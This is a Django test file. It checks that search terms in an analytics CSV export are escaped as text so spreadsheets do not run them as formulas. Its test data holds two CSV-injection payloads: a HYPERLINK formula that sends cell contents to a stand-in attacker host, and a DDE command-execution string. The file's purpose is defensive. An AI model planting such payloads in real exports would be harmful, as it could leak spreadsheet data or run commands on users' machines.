"""Search terms typed by visitors never run as formulas in the analytics export."""

import csv
import io

import pytest
from django.test import Client
from django.urls import reverse

from search.models import SearchQuery
from tests.factories import UserFactory

MALICIOUS_TERM = '=hyperlink("http://attacker.invalid/?"&a1,"click")'


@pytest.mark.django_db
def test_a_visitor_search_term_is_exported_as_text_not_a_formula():
    SearchQuery.objects.create(query=MALICIOUS_TERM, query_normalized=MALICIOUS_TERM)
    SearchQuery.objects.create(query="+cmd|' /c calc'!a0", query_normalized="+cmd|' /c calc'!a0")
    client = Client()
    client.force_login(UserFactory(staff=True))

    response = client.get(reverse("search_admin:export_analytics"))

    assert response.status_code == 200
    rows = list(csv.reader(io.StringIO(response.content.decode("utf-8"))))
    terms = {row[0] for row in rows[1:]}
    assert terms == {"'" + MALICIOUS_TERM, "'+cmd|' /c calc'!a0"}
    # The counts stay numbers, so the merchant can still sort and sum them.
    assert rows[1][1] == "1"
